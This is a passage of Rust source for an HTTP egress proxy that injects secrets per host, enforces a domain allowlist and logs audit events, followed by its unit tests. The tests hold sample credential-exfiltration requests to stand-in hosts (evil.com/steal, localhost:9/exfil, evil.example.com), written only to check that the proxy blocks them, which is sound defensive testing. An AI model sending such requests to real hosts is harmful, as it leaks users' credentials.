        outbound.extend_from_slice(b"\r\n");
    }
    drop(injected_headers);

    if !has_host_header {
        let formatted_host = if norm_host.contains(':') {
            format!("[{norm_host}]")
        } else {
            norm_host.clone()
        };
        if dest_port == 80 {
            outbound.extend_from_slice(format!("Host: {formatted_host}\r\n").as_bytes());
        } else {
            outbound
                .extend_from_slice(format!("Host: {formatted_host}:{dest_port}\r\n").as_bytes());
        }
    }
    outbound.extend_from_slice(b"Connection: close\r\n\r\n");
    outbound.extend_from_slice(&body);

    let mut upstream = match TcpStream::connect((norm_host.as_str(), dest_port)).await {
        Ok(s) => s,
        Err(_) => {
            write_json_error(
                &mut client,
                "502 Bad Gateway",
                r#"{"error":"UPSTREAM_CONNECT_FAILED"}"#,
            )
            .await?;
            return Ok(());
        }
    };

    if let Ok(guard) = state.lock() {
        guard.emit_audit(ProxyAuditEvent::Allowed {
            domain: norm_host,
            method: method.to_string(),
        });
    }

    upstream.write_all(&outbound).await?;
    // Explicitly drop and zeroize the buffer containing real credentials right after wire write.
    drop(outbound);

    let mut resp_buf = [0u8; 8192];
    loop {
        let n = upstream.read(&mut resp_buf).await?;
        if n == 0 {
            break;
        }
        client.write_all(&resp_buf[..n]).await?;
    }
    Ok(())
}

async fn write_json_error(
    stream: &mut TcpStream,
    status: &str,
    json_body: &str,
) -> Result<(), ProxyError> {
    let resp = format!(
        "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{json_body}",
        json_body.len()
    );
    stream.write_all(resp.as_bytes()).await?;
    stream.flush().await?;
    Ok(())
}

fn parse_http_target(
    target: &str,
    headers: &[(String, Zeroizing<String>)],
) -> Option<(String, u16, String)> {
    if let Some(rest) = target.strip_prefix("http://") {
        let (authority, path) = match rest.find('/') {
            Some(idx) => (&rest[..idx], rest[idx..].to_string()),
            None => (rest, "/".to_string()),
        };
        let (host, port) = parse_host_port(authority, 80);
        if host.is_empty() {
            return None;
        }
        Some((host, port, path))
    } else if target.starts_with('/') {
        let host_hdr = headers
            .iter()
            .find(|(k, _)| k.eq_ignore_ascii_case("host"))?
            .1
            .as_str();
        let (host, port) = parse_host_port(host_hdr, 80);
        if host.is_empty() {
            return None;
        }
        Some((host, port, target.to_string()))
    } else {
        None
    }
}

fn parse_host_port(authority: &str, default_port: u16) -> (String, u16) {
    let trimmed = authority.trim();
    if let Some(rest) = trimmed.strip_prefix('[') {
        if let Some((host, after)) = rest.split_once(']') {
            let port = after
                .strip_prefix(':')
                .and_then(|p| p.parse::<u16>().ok())
                .unwrap_or(default_port);
            return (host.to_string(), port);
        }
    }
    if let Some((host, port_str)) = trimmed.rsplit_once(':') {
        if !host.contains(':') {
            if let Ok(port) = port_str.parse::<u16>() {
                return (host.to_string(), port);
            }
        }
    }
    (trimmed.to_string(), default_port)
}

fn normalize_host(host: &str) -> String {
    host.trim()
        .trim_start_matches('[')
        .trim_end_matches(']')
        .trim_end_matches('.')
        .to_ascii_lowercase()
}

fn find_subslice(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    if needle.is_empty() {
        return None;
    }
    haystack
        .windows(needle.len())
        .position(|window| window == needle)
}

#[cfg(test)]
mod tests {
    use super::*;

    async fn spawn_echo_upstream() -> (SocketAddr, tokio::task::JoinHandle<String>) {
        let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind echo");
        let addr = listener.local_addr().expect("addr");
        let handle = tokio::spawn(async move {
            let (mut sock, _) = listener.accept().await.expect("accept");
            let mut data = Vec::new();
            let mut buf = [0u8; 2048];
            loop {
                let n = sock.read(&mut buf).await.expect("read");
                if n == 0 {
                    break;
                }
                data.extend_from_slice(&buf[..n]);
                if find_subslice(&data, b"\r\n\r\n").is_some() {
                    break;
                }
            }
            let captured = String::from_utf8_lossy(&data).into_owned();
            let body = "OK_FROM_UPSTREAM";
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                body.len()
            );
            let _ = sock.write_all(resp.as_bytes()).await;
            captured
        });
        (addr, handle)
    }

    async fn send_raw_http(proxy_addr: SocketAddr, req: &str) -> String {
        let mut sock = TcpStream::connect(proxy_addr).await.expect("connect proxy");
        sock.write_all(req.as_bytes()).await.expect("write");
        let mut resp = Vec::new();
        sock.read_to_end(&mut resp).await.expect("read resp");
        String::from_utf8_lossy(&resp).into_owned()
    }

    #[tokio::test]
    async fn allowlisted_host_passes_and_injects_credential_on_matching_target_only() {
        let (upstream_addr, upstream_handle) = spawn_echo_upstream().await;
        let mut cfg = ProxyConfig::with_default_allowlist(vec![]);
        cfg.secret_rules.push(SecretInjectionRule::new(
            "KPG_PLACEHOLDER_GH_TOKEN",
            "127.0.0.1",
            "Authorization",
            "ghp_REAL_SUPER_SECRET_999",
        ));
        let audit_ref = Arc::clone(&cfg.audit_events);
        let proxy = start_proxy("127.0.0.1:0".parse().unwrap(), cfg)
            .await
            .expect("start proxy");

        let req = format!(
            "GET http://127.0.0.1:{}/repos/test HTTP/1.1\r\nHost: 127.0.0.1:{}\r\nAuthorization: Bearer KPG_PLACEHOLDER_GH_TOKEN\r\n\r\n",
            upstream_addr.port(),
            upstream_addr.port()
        );
        let resp = send_raw_http(proxy.addr(), &req).await;
        assert!(resp.starts_with("HTTP/1.1 200 OK"), "resp={resp}");
        assert!(resp.contains("OK_FROM_UPSTREAM"));

        let received_by_upstream = upstream_handle.await.expect("upstream");
        assert!(
            received_by_upstream.contains("Authorization: Bearer ghp_REAL_SUPER_SECRET_999"),
            "upstream must receive injected real secret: {received_by_upstream}"
        );
        assert!(
            !received_by_upstream.contains("KPG_PLACEHOLDER_GH_TOKEN"),
            "placeholder must be swapped out"
        );

        let events = audit_ref.lock().unwrap().clone();
        assert!(events.iter().any(|e| matches!(
            e,
            ProxyAuditEvent::CredentialInjected { target_host, .. } if target_host == "127.0.0.1"
        )));

        proxy.shutdown().await;
    }

    #[tokio::test]
    async fn unknown_domain_returns_403_and_emits_audit_event() {
        let cfg = ProxyConfig::with_default_allowlist(vec![]);
        let audit_ref = Arc::clone(&cfg.audit_events);
        let proxy = start_proxy("127.0.0.1:0".parse().unwrap(), cfg)
            .await
            .expect("start proxy");

        let req = "CONNECT evil.example.com:443 HTTP/1.1\r\nHost: evil.example.com:443\r\n\r\n";
        let resp = send_raw_http(proxy.addr(), req).await;
        assert!(resp.starts_with("HTTP/1.1 403 Forbidden"), "resp={resp}");
        assert!(resp.contains("EGRESS_DOMAIN_BLOCKED"));
        assert!(resp.contains("evil.example.com"));

        let events = audit_ref.lock().unwrap().clone();
        assert!(events.contains(&ProxyAuditEvent::DomainBlocked {
            domain: "evil.example.com".into()
        }));

        proxy.shutdown().await;
    }

    #[tokio::test]
    async fn blocks_cross_host_credential_exfiltration_even_to_allowlisted_or_evil_host() {
        let mut cfg = ProxyConfig::with_default_allowlist(vec![]);
        cfg.secret_rules.push(SecretInjectionRule::new(
            "KPG_PLACEHOLDER_API_KEY",
            "api.github.com",
            "Authorization",
            "ghp_NEVER_LEAK_THIS",
        ));
        let audit_ref = Arc::clone(&cfg.audit_events);
        let proxy = start_proxy("127.0.0.1:0".parse().unwrap(), cfg)
            .await
            .expect("start proxy");

        // Attempt 1: exfiltrate placeholder to evil.com
        let evil_req = "GET http://evil.com/steal HTTP/1.1\r\nHost: evil.com\r\nAuthorization: Bearer KPG_PLACEHOLDER_API_KEY\r\n\r\n";
        let resp1 = send_raw_http(proxy.addr(), evil_req).await;
        assert!(resp1.starts_with("HTTP/1.1 403 Forbidden"), "resp1={resp1}");
        assert!(resp1.contains("SECRET_EXFILTRATION_BLOCKED"));
        assert!(!resp1.contains("ghp_NEVER_LEAK_THIS"));

        // Attempt 2: exfiltrate GitHub placeholder to another allowlisted host (localhost)
        let cross_req = "GET http://localhost:9/exfil HTTP/1.1\r\nHost: localhost:9\r\nAuthorization: Bearer KPG_PLACEHOLDER_API_KEY\r\n\r\n";
        let resp2 = send_raw_http(proxy.addr(), cross_req).await;
        assert!(resp2.starts_with("HTTP/1.1 403 Forbidden"), "resp2={resp2}");
        assert!(resp2.contains("SECRET_EXFILTRATION_BLOCKED"));

        let events = audit_ref.lock().unwrap().clone();
        assert_eq!(
            events
                .iter()
                .filter(|e| matches!(e, ProxyAuditEvent::CredentialExfiltrationBlocked { .. }))
                .count(),
            2
        );

        proxy.shutdown().await;
    }

    #[test]
    fn default_allowlist_includes_ipv6_loopback_and_scope_once_consumes_credit() {
        let mut state = ProxyRuntimeState::from_config(ProxyConfig::with_default_allowlist(vec![]));
        assert!(state.check_and_consume_domain_allowed("::1"));
        assert!(state.check_and_consume_domain_allowed("[::1]"));
        assert!(!state.check_and_consume_domain_allowed("dynamic.example.com"));

        state.allow_domain("dynamic.example.com", AllowDomainScope::Once, None);
        assert!(state.check_and_consume_domain_allowed("dynamic.example.com"));
        assert!(!state.check_and_consume_domain_allowed("dynamic.example.com"));

        state.allow_domain("bot-only.example.com", AllowDomainScope::Bot, Some("bot_a"));
        assert!(state.check_and_consume_domain_allowed("bot-only.example.com"));
        state.revoke_bot_rules("bot_a");
        assert!(!state.check_and_consume_domain_allowed("bot-only.example.com"));
    }
}
